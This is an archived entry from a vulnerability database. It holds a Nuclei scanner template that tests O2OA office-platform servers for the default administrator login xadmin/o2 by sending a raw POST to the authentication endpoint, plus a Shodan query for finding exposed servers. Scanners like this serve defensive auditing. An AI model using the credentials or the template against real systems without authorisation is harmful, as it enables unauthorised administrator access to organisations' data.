---
title: 'o2oa-default-login: O2OA - Default Login'
cve: ''
severity: 高危
type: ''
vendor: zoneland
product: O2OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/o2oa/o2oa-default-login.yaml
biupoc_url: https://poc.biu.life/ti/hSJcWMwrpHmTMeE0QTTZAOhpBVdTrJDea3Vy6bVTC5aflQy1mhbmzXugRM3cQQ7_vIc_SCW9_SY_
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/o2oa/o2oa-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://www.o2oa.net/
- https://o2oa.cn/
- https://github.com/SleepingBag945/dddd
---

# o2oa-default-login: O2OA - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hSJcWMwrpHmTMeE0QTTZAOhpBVdTrJDea3Vy6bVTC5aflQy1mhbmzXugRM3cQQ7_vIc_SCW9_SY_) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：O2OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

O2OA is an open source and free enterprise and team office platform. It provides four major platforms portal management, process management, information management, and data management. It integrates many functions such as work reporting, project collaboration, mobile OA, document sharing, process approval, and data collaboration. Meet various management and collaboration needs of enterprises.

## PoC

```yaml
id: o2oa-default-login

info:
  name: O2OA - Default Login
  author: SleepingBag945
  severity: high
  description: |
    O2OA is an open source and free enterprise and team office platform. It provides four major platforms portal management, process management, information management, and data management. It integrates many functions such as work reporting, project collaboration, mobile OA, document sharing, process approval, and data collaboration. Meet various management and collaboration needs of enterprises.
  classification:
    cpe: cpe:2.3:a:zoneland:o2oa:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: zoneland
    product: o2oa
    shodan-query: title=="O2OA"
  tags: o2oa,default-login,vuln

http:
  - raw:
      - |
        POST /x_organization_assemble_authentication/jaxrs/authentication/captcha HTTP/1.1
        Host: {{Hostname}}
        Cookie: x-token=anonymous
        Authorization: anonymous
        Accept: text/html,application/json,*/*
        Content-Type: application/json; charset=UTF-8

        {"credential":"{{username}}","password":"{{password}}"}

    payloads:
      username:
        - 'xadmin'
      password:
        - 'o2'
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "\"type\": \"success\""
          - "distinguishedName"
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4b0a004830460221008422f29f468d825d73af24451ab18c125c8d39d0910de31969dbb5360e08c523022100d2542b4d1c03df0a55e3af3d6f7a50583c5c1e139dbc3c7bf8aea5920f4db3ac:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_o2oa-default-login-o2oa-default-login.yaml`](../../pocs/2025/2025_o2oa-default-login-o2oa-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/o2oa/o2oa-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/o2oa/o2oa-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://www.o2oa.net/
- https://o2oa.cn/
- https://github.com/SleepingBag945/dddd
